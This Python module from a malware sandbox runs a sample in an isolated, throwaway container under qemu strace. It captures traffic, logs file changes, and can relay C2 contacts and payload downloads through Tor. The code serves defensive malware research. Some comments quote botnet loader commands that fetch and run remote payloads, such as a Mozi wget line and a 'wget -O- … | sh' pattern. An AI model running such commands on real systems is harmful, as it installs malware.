# SPDX-License-Identifier: LicenseRef-CMSD-1.0
# Copyright (c) 2026 CyberMind — Gérald Kerma <devel@cybermind.fr>
# Source-Disclosed License — All rights reserved except as expressly granted.
# See LICENCE-CMSD-1.0.md for terms.
"""Un passage du banc (#4574) : UN échantillon dans UN clone éphémère isolé, sous qemu-user -strace, puis destruction.

Ordre : durée bornée → arch (lecture d'octets, refus `arch_inconnue` sans clone) → verrou (un seul passage) →
nettoyage des restes d'un passage interrompu → preuve d'isolement du banc (refus sinon) → identifiant écrit dans
/run/secubox-sas-banc/passage (lu par le puits) → clone (sans démarrage) → démarrage vérifié → échantillon copié dans
le tmpfs du clone (/tmp/banc/x, 0555, appartenant au root du clone) → capture pcap → exécution par l'invité (uid 1000)
sous `timeout` → tous les processus de l'invité tués → relevé du tmpfs (tar lu en flux) et de la couche haute →
arrêt, destruction, identifiant effacé (même en erreur) → rapport.json.
L'échantillon n'est JAMAIS exécuté ni ouvert sur l'hôte autrement qu'en lecture d'octets.
"""
from __future__ import annotations

import argparse
import fcntl
import hashlib
import json
import os
import re
import secrets
import signal
import stat
import subprocess
import sys
import threading
import time
from datetime import datetime, timezone
from pathlib import Path

from .arch import detecter_arch
from .clone import (RELAIS_PASSAGE_MAX, Chemins, Clone, ErreurBanc, ctl, lire_c2, lire_compte, orphelins,
                    verifier_compte)
from .contacts import analyser_pcap, lire_c2_groupes
from .diff import PREFIXE_TRACE, TEXTES_MAX, persistant, tmpfs_depuis_tar
from . import alerte as al
from . import botnets as bt
from . import permanence as pm
from . import agents as ag
from . import analyste
from . import apercu as ap
from . import collecte_tor as ct
from . import conversations as cv
from . import extraits as ex
from . import reglage as rg
from . import rejeu as rj
from . import sursis as su
from . import traces as tr
from . import zipae

# #4657 : 240 s au plus (240 + relances + seconde charge tiennent dans la vie du clone, RuntimeMaxSec=600).
DUREE_MIN, DUREE_MAX, DUREE_DEFAUT = 60, 240, 90
MAX_ECHANTILLON = 32 << 20
MAX_STRACE = 16 << 20
MAX_SORTIE = 1 << 20
APERCU_SORTIE = 4096
MAX_TAR = 80 << 20
DELAI_RELEVE = 30
ECHELLE = 1.0  # tests seulement : raccourcit l'échéance sans changer les bornes
DANS_CLONE = "/tmp/banc/x"


def verifier_duree(duree: int) -> int:
    if isinstance(duree, bool) or not isinstance(duree, int) or not DUREE_MIN <= duree <= DUREE_MAX:
        raise ValueError(f"durée hors bornes {DUREE_MIN}-{DUREE_MAX} s")
    return duree


def audit(evenement: str, ident: str, raison: str) -> None:
    """Audit root append-only par le ctl ; un échec d'audit n'arrête pas le nettoyage."""
    ctl("audit", evenement, ident or "-", raison, delai=15)


_TYPE_SIGNAL = re.compile(r"[a-z_]{1,40}")


def _relayer_alertes_garde(c: Chemins) -> None:
    """SBX Vivarium (#4663) : relaie les demandes déposées par le puits confiné dans <run>/alertes-garde/ (une par
    activation : tâche reçue, module poussé, pair annoncé) vers l'audit root (`sas_banc_alerte`), puis CONSOMME chaque
    fichier. Le puits (uid secubox-sas-banc) n'écrit pas audit.log ; l'orchestrateur le fait par le ctl. Jamais bloquant.
    La notification garde (courriel/SMS) et l'entrée Hall restent à câbler ; l'audit et alertes.jsonl suffisent au labo."""
    d = c.run / "alertes-garde"
    try:
        fichiers = sorted(p for p in d.iterdir() if p.name.endswith(".json"))
    except OSError:
        return
    for f in fichiers[:pm.LIGNES_MAX]:
        passage, typ = "-", None
        try:
            fd = os.open(f, os.O_RDONLY | os.O_NOFOLLOW | os.O_CLOEXEC)
            with os.fdopen(fd, "rb") as h:
                data = json.loads(h.read(64 * 1024))
            if isinstance(data, dict):
                p = str(data.get("passage") or "-")
                t = str(data.get("type") or "")
                passage = p if pm.ID.fullmatch(p) else "-"
                typ = t if _TYPE_SIGNAL.fullmatch(t) else None
        except (OSError, ValueError):
            typ = None
        if typ is not None:
            try:
                audit("sas_banc_alerte", passage, "vivarium_" + typ)
            except Exception as e:  # noqa: BLE001 — un échec de relais ne doit jamais bloquer, mais est tracé
                print(f"vivarium : relais garde {typ} ({passage}) : {type(e).__name__}", file=sys.stderr)
        try:
            f.unlink()
        except OSError:
            pass


class _Allume(Exception):
    """Fin normale d'un passage dont le clone reste ALLUMÉ en sursis (0.35.0)."""


def _c2_vivant_en_cours(dossier: Path) -> bool:
    """C2 vivant (échange établi) dans la capture en cours (tcpdump -U : paquets écrits au fil de l'eau)."""
    try:
        return bool(pm.c2_vivant({"contacts": analyser_pcap(dossier / "flux.pcap").get("contacts") or []}))
    except Exception:  # noqa: BLE001 — dans le doute, clone arrêté comme avant
        return False


def _garder_allume(c: Chemins, clone: Clone, ident: str, octets: bytes, arch: str, compte: str, rapport: dict) -> bool:
    """Prolonge l'unité du clone pour la durée du sursis (ctl `prolonger … sursis`) puis relance l'échantillon dans le
    clone vivant (tué en fin d'exécution, comme toujours) : la vie le reprend tel quel, sans redémarrer ni relancer.
    Échec de prolongation : False, clone arrêté comme avant (jamais un clone tué en plein sursis par RuntimeMaxSec)."""
    if ctl("prolonger", clone.nom, "sursis", delai=30).returncode != 0:
        rapport["sursis_allume_refus"] = "prolongation"
        audit("banc_refus", ident, "sursis_allume_prolongation")
        return False
    try:
        _copier(clone, octets)
        clone.executer(arch, compte, stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    except Exception as e:  # noqa: BLE001 — relance impossible : clone arrêté comme avant
        rapport["sursis_allume_refus"] = "relance:" + type(e).__name__
        audit("banc_refus", ident, "sursis_allume_relance")
        return False
    rapport["relance_sursis"] = True
    return True


def _eteindre(c: Chemins, clone: Clone) -> None:
    clone.arreter()
    for f in (c.passage_courant, c.run / "c2.json"):
        try:
            f.unlink()
        except FileNotFoundError:
            pass


def expirer_sursis(c: Chemins) -> list[str]:
    """#4666 : sursis échus détruits (le ctl arrête l'unité d'abord, clone allumé compris), `<run>/passage` et c2.json
    libérés s'ils visaient ce passage, chaque fin auditée."""
    faits = su.expirer(c.run, lambda nom: Clone(c, nom).detruire())
    for p in faits:
        su.liberer_courant(c.passage_courant, c.run, p)
        audit("banc_passage", p, "sursis_echu")
    return faits


def nettoyer(c: Chemins) -> list[str]:
    """Restes d'un passage interrompu : captures tcpdump, clones orphelins, temporaires du puits tué, identifiant."""
    ctl("captures-orphelines", delai=30)
    # #4666 : un clone en sursis (C2 vivant, arrêté) ou pensionnaire n'est pas orphelin ; un sursis échu est détruit.
    expirer_sursis(c)
    epargnes = su.garder(c.run)
    vus = [n for n in orphelins(c) if n not in epargnes]
    for nom in vus:
        cl = Clone(c, nom)
        cl.arreter()
        cl.detruire()
    if c.passages.is_dir():
        for motif in ("*/charges/.tmp-clair-*", "*/charges/.tmp-zip-*"):
            for p in c.passages.glob(motif):
                try:
                    p.unlink()
                except OSError:
                    pass
    try:
        c.passage_courant.unlink()
    except FileNotFoundError:
        pass
    return vus


def _lire_echantillon(chemin: Path) -> bytes:
    fd = os.open(chemin, os.O_RDONLY | os.O_NOFOLLOW)
    with os.fdopen(fd, "rb") as f:
        if not os.path.isfile(chemin):
            raise ErreurBanc("echantillon_invalide")
        octets = f.read(MAX_ECHANTILLON + 1)
    if not octets or len(octets) > MAX_ECHANTILLON:
        raise ErreurBanc("echantillon_taille")
    return octets


def _ecrire_atomique(chemin: Path, texte: str, mode: int = 0o644) -> None:
    tmp = chemin.with_name(f".{chemin.name}.{os.getpid()}")
    fd = os.open(tmp, os.O_WRONLY | os.O_CREAT | os.O_TRUNC | os.O_NOFOLLOW, mode)
    with os.fdopen(fd, "w") as f:
        f.write(texte)
    os.replace(tmp, chemin)


def _signaler(p: subprocess.Popen) -> None:
    """kill d'un `sudo -n secubox-sas-bancctl …` : le processus appartient à root, le compte du banc n'a pas le droit
    de le signaler (PermissionError, passages « erreur interne » du 09/12). Refus ignoré : fermer ses tubes suffit
    (le ctl reçoit SIGPIPE et sort)."""
    try:
        p.kill()
    except (PermissionError, ProcessLookupError):
        pass


def _clore(p: subprocess.Popen, delai: float = 30) -> None:
    """Fin d'un flux du ctl : tubes fermés (SIGPIPE au ctl), signal tenté, attente bornée ; jamais d'exception."""
    for f in (p.stdin, p.stdout, p.stderr):
        try:
            if f:
                f.close()
        except OSError:
            pass
    _signaler(p)
    try:
        p.wait(timeout=delai)
    except subprocess.TimeoutExpired:
        pass


def _copier(clone: Clone, octets: bytes, fichier: str = "x") -> None:
    a = (fichier,) if fichier != "x" else ()  # x implicite (doublures de test et ctl d'avant 0.9.2)
    p = clone.deposer(*a, stdin=subprocess.PIPE, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    try:
        p.communicate(octets, timeout=60)
    except subprocess.TimeoutExpired:
        _clore(p)
    if p.returncode != 0:
        raise ErreurBanc("copie_echec")


def _drainer_borne(source, cible: Path, limite: int, etat: dict) -> None:
    ecrit = 0
    with open(cible, "wb") as f:
        for bloc in iter(lambda: source.read(1 << 16), b""):
            if ecrit < limite:
                part = bloc[: limite - ecrit]
                f.write(part)
                ecrit += len(part)
                if len(part) < len(bloc):
                    etat["tronque"] = True
            else:
                etat["tronque"] = True  # coupure : la suite est lue et jetée, l'invité n'est jamais bloqué
    etat["octets"] = ecrit


_LIGNE_HOTE = re.compile(rb"^\s*\d+\s+\d{1,12}\.\d{6}\s")
LIGNE_EN_COURS_MAX = 1 << 16


def _drainer_trace(source, cible: Path, hote: Path, limite: int, etat: dict, etat_hote: dict) -> None:
    """Sortie d'erreur commune (#4631) : lignes strace hôte horodatées vers hote.txt, le reste (qemu -strace) vers
    strace.txt ; chacun borné à `limite`, la suite lue et jetée (l'invité n'est jamais bloqué)."""
    ecrits = {"q": 0, "h": 0}
    reste = b""
    with open(cible, "wb") as fq, open(hote, "wb") as fh:
        def ecrire(ligne: bytes) -> None:
            k, f, e = ("h", fh, etat_hote) if _LIGNE_HOTE.match(ligne) else ("q", fq, etat)
            if ecrits[k] < limite:
                part = ligne[: limite - ecrits[k]]
                f.write(part)
                ecrits[k] += len(part)
                if len(part) < len(ligne):
                    e["tronque"] = True
            else:
                e["tronque"] = True
        for bloc in iter(lambda: source.read(1 << 16), b""):
            reste += bloc
            *lignes, reste = reste.split(b"\n")
            for ligne in lignes:
                ecrire(ligne + b"\n")
            if len(reste) > LIGNE_EN_COURS_MAX:
                ecrire(reste)
                reste = b""
        if reste:
            ecrire(reste)
    etat["octets"], etat_hote["octets"] = ecrits["q"], ecrits["h"]


def _executer(clone: Clone, arch: str, duree: int, dossier: Path, compte: str = "invite", fichier: str = "x",
              strace: Path | None = None, sortie: Path | None = None, arg: str | None = None,
              hote: Path | None = None) -> dict:
    etat = {"octets": 0, "tronque": False}
    etat_hote = {"octets": 0, "tronque": False}
    strace = strace or dossier / "strace.txt"
    hote = hote or dossier / "hote.txt"
    sortie = sortie or dossier / "sortie.txt"
    kw = {"fichier": fichier} if fichier != "x" else {}
    if arg:
        kw["arg"] = arg
    p = clone.executer(arch, compte, stdin=subprocess.DEVNULL, stdout=subprocess.PIPE, stderr=subprocess.PIPE, **kw)
    t = threading.Thread(target=_drainer_trace, args=(p.stderr, strace, hote, MAX_STRACE, etat, etat_hote),
                         daemon=True)
    t.start()
    # Sortie propre de la charge (stdout), d'ordinaire perdue : gardée pour être relue (#4574).
    etat_sortie = {"octets": 0, "tronque": False}
    ts = threading.Thread(target=_drainer_borne, args=(p.stdout, sortie, MAX_SORTIE, etat_sortie),
                          daemon=True)
    ts.start()
    echeance = False
    fin_processus = None
    debut = time.monotonic()
    try:
        code = p.wait(timeout=duree * ECHELLE)
        fin_processus = (time.monotonic() - debut) / max(ECHELLE, 1e-6)
        # Un bot se détache (fork puis sortie du parent) : ses démons vivent encore dans le clone. Les laisser agir
        # jusqu'à l'échéance au lieu de tout tuer à la sortie du premier processus (#4574, Mozi tué à 6 s sur 90).
        reste = duree * ECHELLE - (time.monotonic() - debut)
        if reste > 0:
            time.sleep(reste)
    except subprocess.TimeoutExpired:
        echeance = True
        # Le sudo appartient à root : SIGTERM refusé (PermissionError, terrain 09/12 après 0.9.5). On achève d'abord
        # l'invité ; lxc-attach puis sudo sortent d'eux-mêmes.
        try:
            p.terminate()
        except (PermissionError, ProcessLookupError):
            pass
        _tuer_invite(clone, compte)
        try:
            p.wait(timeout=10)
        except subprocess.TimeoutExpired:
            _clore(p)
    _tuer_invite(clone, compte)
    t.join(10)
    ts.join(10)
    try:
        apercu = sortie.read_bytes()[:APERCU_SORTIE].decode("utf-8", "replace")
    except OSError:
        apercu = ""
    return {"echeance": echeance, "code_sortie": None if echeance else code, "strace": etat, "trace_hote": etat_hote,
            "sortie": {**etat_sortie, "apercu": apercu},
            "fin_processus_s": None if fin_processus is None else round(fin_processus, 1)}


def _tuer_invite(clone: Clone, compte: str = "invite") -> None:
    """kill -9 -1 sous le compte de l'exécution : tous ses processus (forks compris), avant le relevé."""
    try:
        k = clone.tuer(compte, stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        k.wait(timeout=10)
    except (OSError, subprocess.TimeoutExpired):
        pass


class _Borne:
    def __init__(self, f, limite: int):
        self.f, self.reste = f, limite

    def read(self, n: int = -1) -> bytes:
        if self.reste <= 0:
            raise OSError("relevé trop volumineux")
        n = self.reste if n is None or n < 0 else min(n, self.reste)
        b = self.f.read(n)
        self.reste -= len(b)
        return b


def _relever_tmpfs(clone: Clone, garder: dict | None = None, compte: str = "invite", textes: list | None = None,
                   elfs: dict | None = None, traces: dict | None = None) -> list[dict]:
    p = clone.relever(compte, stdin=subprocess.DEVNULL, stdout=subprocess.PIPE, stderr=subprocess.DEVNULL)
    minuteur = threading.Timer(DELAI_RELEVE, _signaler, args=(p,))
    minuteur.start()
    try:
        return tmpfs_depuis_tar(_Borne(p.stdout, MAX_TAR), exclure=frozenset({"/tmp/banc", DANS_CLONE}), garder=garder,
                                prefixe=rj.REP + "/", textes=textes, elfs=elfs, traces=traces, racine=True)
    finally:
        minuteur.cancel()
        _clore(p)


CATALOGUE_MAX = 20
MOTIF_CATALOGUE = re.compile(r"[A-Za-z0-9][A-Za-z0-9._-]{0,63}")


def _deposer_catalogue(source: Path | None, dossier: Path) -> list[dict]:
    """Copie le catalogue (charges déjà collectées, nommées comme le chargeur les demande) dans passages/<id>/catalogue.
    Fichiers réguliers seulement, jamais suivis par lien, noms stricts, 20 Mo et 20 fichiers au plus."""
    if source is None:
        return []
    d = dossier / "catalogue"
    d.mkdir(mode=0o750)
    res = []
    for p in sorted(Path(source).iterdir())[:CATALOGUE_MAX * 4]:
        if len(res) >= CATALOGUE_MAX or not MOTIF_CATALOGUE.fullmatch(p.name) or ".." in p.name:
            continue
        try:
            fd = os.open(p, os.O_RDONLY | os.O_NOFOLLOW)
        except OSError:
            continue
        with os.fdopen(fd, "rb") as f:
            if not stat.S_ISREG(os.fstat(f.fileno()).st_mode):
                continue
            b = f.read((20 << 20) + 1)
        if len(b) > 20 << 20:
            continue
        _ecrire_atomique_octets(d / p.name, b)
        res.append({"nom": p.name, "taille": len(b), "sha256": hashlib.sha256(b).hexdigest()})
    return res


# --- Relais direct restreint aux téléchargements de la session (#4657) ----------------------------------------------
# Le puits ne relaie que (schéma, hôte, port, nom final) écrits ici AVANT le démarrage du clone ; absent ou invalide :
# rien n'est relayé (échec fermé, côté puits). Un échantillon seul n'a aucune commande : rien n'est relayé.
FICHIER_AUTORISE = "relais-autorise.json"
FORMAT_AUTORISE = "secubox-sas-banc/relais-autorise/1"
AUTORISE_MAX = 64  # = AutoriseEntreesMax du puits
_URL_TELECHARGEMENT = re.compile(r"\b(https?|ftp|tftp)://([A-Za-z0-9](?:[A-Za-z0-9.-]{0,251}[A-Za-z0-9])?)"
                                 r"(?::([0-9]{1,5}))?(/[^\s;|&'\"<>`()]{0,1024})")
_PORT_SCHEMA = {"http": 80, "https": 443, "ftp": 21, "tftp": 69}
_HOTE = re.compile(r"[A-Za-z0-9](?:[A-Za-z0-9.-]{0,251}[A-Za-z0-9])?")
_SEPARATEURS = re.compile(r"[;&|()`]+|\$\(")


def _nom_charge(chemin: str) -> str | None:
    nom = chemin.split("?", 1)[0].split("#", 1)[0].rsplit("/", 1)[-1]
    return nom if MOTIF_CATALOGUE.fullmatch(nom) and ".." not in nom else None


def _tftp_ftpget(mots: list[str]) -> list[tuple[str, str, int, str]]:
    """busybox « tftp [-g] -r FICHIER [-l LOCAL] HÔTE [PORT] », « tftp HÔTE -c get FICHIER », « ftpget [-u U -p P]
    HÔTE LOCAL [DISTANT] »."""
    out = []
    for i, m in enumerate(mots):
        outil = m.rsplit("/", 1)[-1]
        if outil not in ("tftp", "ftpget"):
            continue
        args, j, noms, positions = mots[i + 1:i + 16], 0, [], []
        while j < len(args):
            a = args[j]
            if outil == "tftp" and a == "-r" and j + 1 < len(args):
                noms.append(args[j + 1])
                j += 2
            elif outil == "tftp" and a == "-c" and j + 2 < len(args) and args[j + 1] == "get":
                noms.append(args[j + 2])
                j += 3
            elif a in ("-l", "-u", "-p", "-P", "-b") and j + 1 < len(args):
                j += 2
            elif a.startswith("-"):
                j += 1
            else:
                positions.append(a)
                j += 1
        if not positions or not _HOTE.fullmatch(positions[0]):
            continue
        hote = positions[0]
        if outil == "tftp":
            port = int(positions[1]) if len(positions) > 1 and positions[1].isdigit() else 69
            out += [("tftp", hote, port, n) for n in noms]
        elif len(positions) > 1:
            out.append(("ftp", hote, 21, positions[2] if len(positions) > 2 else positions[1]))
    return out


# Chargeur à hôte-GABARIT : « wget http://%s:%d/Mozi.m », « tftp -r x.mips %s » — l'hôte réel est rempli à l'exécution
# par le pair C2/DHT, absent de la commande captée. Le nom final du chemin, lui, est LITTÉRAL. Capture schéma + chemin
# quel que soit l'hôte (placeholder compris) ; l'hôte sera RÉSOLU vers les C2 connus de l'échantillon (#4666).
_URL_GABARIT = re.compile(r"\b(https?|ftp|tftp)://(\S*?)(/[^\s;|&'\"<>`()]{1,1024})")
_HOTE_GABARIT = re.compile(r"%[sd]|\$\{|\$[A-Za-z_]|[%*?]")  # marques d'un hôte non littéral


def _port_c2(dest: str, defaut: int) -> tuple[str, int]:
    """Découpe « hote:port » d'un C2 connu ; port du C2 ou port par défaut du schéma si absent/invalide."""
    h, _, p = dest.rpartition(":")
    if h and p.isdigit() and 1 <= int(p) <= 65535:
        return h, int(p)
    return dest, defaut


def noms_gabarits(commandes: list[str]) -> list[tuple[str, int, str]]:
    """(schema, port_schema, nom) des chargeurs à hôte-gabarit (hôte non littéral) : le NOM est littéral, l'hôte non."""
    out: list[tuple[str, int, str]] = []
    for cmd in commandes:
        if not isinstance(cmd, str):
            continue
        for schema, hote, chemin in _URL_GABARIT.findall(cmd[:8192]):
            if _HOTE.fullmatch(hote):  # hôte littéral : traité par urls_de_session, pas ici
                continue
            if not (hote == "" or _HOTE_GABARIT.search(hote)):
                continue
            nom = _nom_charge(chemin)
            t = (schema, _PORT_SCHEMA[schema], nom)
            if nom and t not in out and len(out) < AUTORISE_MAX:
                out.append(t)
    return out


def urls_de_session(commandes: list[str], c2_connus: list[str] | None = None) -> list[dict]:
    """Téléchargements nommés par les commandes de la session (wget, curl, tftp, ftp, ftpget) : {schema, hote, port,
    nom} (nom final du chemin, sans requête), uniques, AUTORISE_MAX au plus. Les chargeurs à hôte-GABARIT (Mozi :
    « wget http://%s:%d/Mozi.m ») sont RÉSOLUS vers chaque C2 connu de l'échantillon (`c2_connus`, host:port) : à
    l'exécution le clone contacte le vrai C2, dont l'URL figure alors dans la liste et la charge est collectée (#4666)."""
    vus: list[dict] = []

    def ajouter(schema: str, hote: str, port: int, chemin: str) -> None:
        nom = _nom_charge(chemin)
        # chemin complet sans requête : le puits n'envoie à l'amont QUE ce chemin (relecture #4657).
        brut = chemin.split("?", 1)[0].split("#", 1)[0]
        e = {"schema": schema, "hote": hote.lower().rstrip("."), "port": port, "nom": nom,
             "chemin": "/" + brut.lstrip("/")}
        if nom and _HOTE.fullmatch(e["hote"]) and 1 <= port <= 65535 and e not in vus and len(vus) < AUTORISE_MAX:
            vus.append(e)

    for cmd in commandes:
        if not isinstance(cmd, str):
            continue
        cmd = cmd[:8192]
        for schema, hote, port, chemin in _URL_TELECHARGEMENT.findall(cmd):
            ajouter(schema, hote, int(port) if port else _PORT_SCHEMA[schema], chemin)
        for bout in _SEPARATEURS.split(cmd):
            for schema, hote, port, nom in _tftp_ftpget(bout.split()):
                ajouter(schema, hote, port, nom)
    # Résolution des gabarits vers les C2 connus (host:port). Le chemin autorisé reste « /<nom> » (le nom littéral).
    gabarits = noms_gabarits(commandes)
    for dest in (c2_connus or [])[:RELAIS_PASSAGE_MAX]:
        for schema, port_schema, nom in gabarits:
            hote, port = _port_c2(dest, port_schema)
            ajouter(schema, hote, port, "/" + nom)
    return vus


def ecrire_autorise(dossier: Path, commandes: list[str] | None, c2_connus: list[str] | None = None) -> list[dict]:
    """passages/<id>/relais-autorise.json, écrit AVANT le démarrage du clone (liste vide sans session). `c2_connus` :
    C2 déjà identifiés pour l'échantillon, cibles de résolution des chargeurs à hôte-gabarit (#4666)."""
    urls = urls_de_session(commandes or [], c2_connus)
    _ecrire_atomique(dossier / FICHIER_AUTORISE,
                     json.dumps({"format": FORMAT_AUTORISE, "urls": urls}, ensure_ascii=False) + "\n", 0o640)
    return urls


def _relais_par_passage(c: Chemins, ident: str, rapport: dict, reglage_c2: dict) -> None:
    """#4671, mode « passage » du relais Tor : la liste autorisée de CE passage = les C2 que le puits a déjà identifiés
    pour CET échantillon (même sha256, passages antérieurs), RELAIS_PASSAGE_MAX au plus, IPv4 publiques seulement.
    Connue AVANT le démarrage du clone et figée dans c2.json : rien n'est autorisé en cours de passage (une destination
    contactée par l'échantillon peut être une victime de balayage). Aucun C2 connu : relais retiré, le simulateur répond.
    Une ligne d'audit par passage relayé (destinations masquées)."""
    r = reglage_c2.get("relais")
    if not r or r.get("mode") != "passage":
        return
    liste = rg.c2_de_l_echantillon(c.passages, rapport["sha256"], RELAIS_PASSAGE_MAX, exclure=ident)
    rapport["relais_passage"] = [rg.masquer_destination(d) for d in liste]
    if not liste:
        reglage_c2.pop("relais", None)
        reglage_c2["relais_refus"] = "aucun_c2"
        return
    r["destinations"] = liste
    audit("banc_relais_passage", ident, ",".join(rapport["relais_passage"]))


def _audit_relais_transparent(ident: str, flux: list[dict]) -> list[str]:
    """#4675, mode « transparent » : une ligne d'audit par C2 RÉELLEMENT relayé (le puits a journalisé verdict
    « relaye », raison « c2_tor_transparent… » : connexion établie, deux sens relayés par Tor), destination MASQUÉE.
    AUCUN audit pour une tentative non établie (balayage, Tor refusé) : elle n'a jamais atteint Tor. Rend la liste
    masquée pour le rapport. La destination n'est connue qu'APRÈS le passage (choisie par le robot)."""
    vus: list[str] = []
    for ligne in flux:
        if not isinstance(ligne, dict) or ligne.get("verdict") != "relaye":
            continue
        if not str(ligne.get("raison") or "").startswith("c2_tor_transparent"):
            continue
        d = rg.masquer_destination(f"{ligne.get('dest')}:{ligne.get('port')}")
        if d and d not in vus:
            vus.append(d)
            audit("banc_relais_transparent", ident, d)
    return vus


def _collecte_hors_session(ident: str, flux: list[dict], rapport: dict) -> list[str]:
    """#4666 : charges collectées HORS SESSION par Tor (puits, hors_session_tor.go) versées dans secondes_charges
    (dédoublonnées par sha256 ; identique à l'échantillon = « deja_connue »), pour que la page et le pont les comptent.
    Une ligne d'audit par charge réellement collectée, destination MASQUÉE. Rend les destinations masquées auditées."""
    ajouts = ct.charges(flux, rapport.get("sha256"))
    audites: list[str] = []
    for a in ajouts:
        d = rg.masquer_destination(f"{a.pop('dest', None)}:{a.get('port')}")
        if a["statut"] == "tiree" and d:
            audit("banc_collecte_hors_session", ident, f"{d}:{a['sha256']}")
            audites.append(d)
    rapport["secondes_charges"] = ct.fusionner(rapport.get("secondes_charges"), ajouts)
    return audites


def _ecrire_atomique_octets(chemin: Path, b: bytes, mode: int = 0o640) -> None:
    tmp = chemin.with_name(f".{chemin.name}.{os.getpid()}")
    fd = os.open(tmp, os.O_WRONLY | os.O_CREAT | os.O_EXCL | os.O_NOFOLLOW, mode)
    with os.fdopen(fd, "wb") as f:
        f.write(b)
    os.replace(tmp, chemin)


def _lire_flux(dossier: Path) -> list[dict]:
    try:
        return [json.loads(x) for x in (dossier / "flux.jsonl").read_text().splitlines() if x.strip()]
    except (OSError, ValueError):
        return []


def _uptime() -> float:
    try:
        return float(Path("/proc/uptime").read_text().split()[0])
    except (OSError, ValueError, IndexError):
        return 0.0


def passer(echantillon: Path | None, duree: int = DUREE_DEFAUT, chemins: Chemins | None = None,
           catalogue: Path | None = None, session: Path | None = None, compte: str | None = None) -> Path:
    """Passe un échantillon, ou rejoue une session du sas (session=…) ; renvoie le répertoire du passage.
    compte : « invite » ou « racine » ; None = [execution] compte de sas-banc.toml (défaut invite)."""
    c = chemins or Chemins()
    verifier_duree(duree)
    compte = verifier_compte(lire_compte() if compte is None else compte)
    info = None
    if session is not None:
        info = rj.lire_session(Path(session))
        octets = rj.script(info)
    else:
        octets = _lire_echantillon(Path(echantillon))
    arch = detecter_arch(octets[:64])
    if arch is None:
        audit("banc_refus", "-", "arch_inconnue")
        raise ErreurBanc("arch_inconnue")
    c.run.mkdir(parents=True, exist_ok=True)
    fd = os.open(c.verrou, os.O_RDWR | os.O_CREAT | os.O_NOFOLLOW, 0o600)
    try:
        try:
            fcntl.flock(fd, fcntl.LOCK_EX | fcntl.LOCK_NB)
        except BlockingIOError:
            raise ErreurBanc("passage_en_cours") from None
        # 0.35.0 : un clone en sursis ALLUMÉ occupe br-banc (10.101.0.2) jusqu'à son échéance ou son armement.
        expirer_sursis(c)
        tenant = su.allume(c.run)
        if tenant:
            audit("banc_refus", tenant, "sursis_allume")
            raise ErreurBanc("sursis_allume")
        nettoyer(c)
        if not c.puits_pret.exists() or ctl("preuve", delai=30).returncode != 0:
            audit("banc_refus", "-", "preuve_isolement")
            raise ErreurBanc("preuve_isolement")
        return _passer_verrouille(c, octets, arch, duree, catalogue, info, compte)
    finally:
        os.close(fd)


DEPART_COMMANDE_MAX = 512


def _ecrire_depart(dossier: Path, rapport: dict, info: dict | None) -> None:
    """depart.json (#4574, page du banc) : ce que l'API sert d'un passage EN COURS (début, durée, échéance, commandes
    prévues d'un rejeu). Brut : l'API masque les adresses à la lecture. Bornes : ETAPES_MAX commandes de 512 car."""
    d = {"format": "secubox-sas-banc/depart/1", "id": rapport["id"], "debut": rapport["debut"],
         "duree": rapport["duree"], "arch": rapport["arch"], "compte": rapport.get("compte", "invite"), "type": "session" if info is not None else "echantillon"}
    if info is not None:
        d["decor"] = info.get("decor")
        d["commandes"] = [str(x["commande"])[:DEPART_COMMANDE_MAX] for x in info["commandes"][:rj.ETAPES_MAX]]
    _ecrire_atomique(dossier / "depart.json", json.dumps(d, ensure_ascii=False) + "\n", 0o640)


TRACE_ENFANT_MAX = 4 << 20


def _nom_texte(i: int, chemin: str) -> str:
    base = "".join(ch if ch.isalnum() or ch in "._-" else "_" for ch in chemin.rsplit("/", 1)[-1])[:64] or "x"
    return f"textes/{i:02d}-{base}"


def _garder_textes(dossier: Path, textes: list[tuple[str, dict]]) -> list[dict]:
    """Petits fichiers texte (tmpfs, couche haute) : contenu chiffré dans textes.zip (AES « infected »), listé dans
    rapport.json (zone, chemin, taille, sha256, entrée). Jamais de clair sur disque."""
    liste, entrees = [], []
    for zone, t in textes[:TEXTES_MAX]:
        nom = _nom_texte(len(entrees), t["chemin"])
        entrees.append((nom, t["contenu"]))
        liste.append({"zone": zone, "chemin": t["chemin"], "taille": len(t["contenu"]),
                      "sha256": hashlib.sha256(t["contenu"]).hexdigest(), "entree": nom})
    if entrees:
        _ecrire_atomique_octets(dossier / "textes.zip", zipae.ecrire(entrees))
    return liste


CHARGES_TEXTES_MAX = 8
CHARGE_TEXTE_MAX = 256 << 10
_RE_ZIP_CHARGE = re.compile(r"[0-9a-f]{64}\.zip")


def charges_textes(dossier: Path) -> list[tuple[str, dict]]:
    """Charges relayées (ou remises) qui sont des scripts texte (#4657) : un script exécuté à la volée (« wget -O- …
    | sh », install.sh) n'est jamais écrit dans le clone, il n'existe que dans charges/<sha>.zip. Déchiffrées EN
    MÉMOIRE (zip lu sans suivre de lien, borné), gardées si elles commencent par « #! » ou sont du texte UTF-8, 256 Kio
    au plus chacune, CHARGES_TEXTES_MAX au plus ; jamais exécutées. Zone « charge », chemin charges/<sha>.zip."""
    out: list[tuple[str, dict]] = []
    try:
        noms = sorted(n for n in os.listdir(dossier / "charges") if _RE_ZIP_CHARGE.fullmatch(n))[:200]
    except OSError:
        return out
    for n in noms:
        z = _lire_borne(dossier / "charges" / n, zipae.ZIP_MAX)
        if not z:
            continue
        try:
            entrees = zipae.lire_tout(z, maxi=1)
        except (zipae.ZipInvalide, ValueError):
            continue
        b = entrees[0][1] if entrees else b""
        if b and len(b) <= CHARGE_TEXTE_MAX and (b.startswith(b"#!") or ap._est_texte(b)) \
                and not b.startswith(b"\x7fELF"):
            out.append(("charge", {"chemin": f"charges/{n}", "contenu": b}))
            if len(out) >= CHARGES_TEXTES_MAX:
                break
    return out


def _garder_traces(dossier: Path, traces: dict) -> list[str]:
    """Traces qemu des charges lancées par binfmt, recopiées en traces/<pid>.txt (bornées comme strace.txt)."""
    noms = []
    for chemin, b in sorted(traces.items()):
        pid = chemin[len(PREFIXE_TRACE):]
        if not pid.isdigit() or len(pid) > 10:
            continue
        d = dossier / "traces"
        d.mkdir(mode=0o750, exist_ok=True)
        _ecrire_atomique_octets(d / f"{pid}.txt", b[:TRACE_ENFANT_MAX])
        noms.append(f"{pid}.txt")
    return noms


def _lire_trace(p: Path) -> str:
    try:
        return p.read_bytes()[:MAX_STRACE].decode("utf-8", "replace")
    except OSError:
        return ""


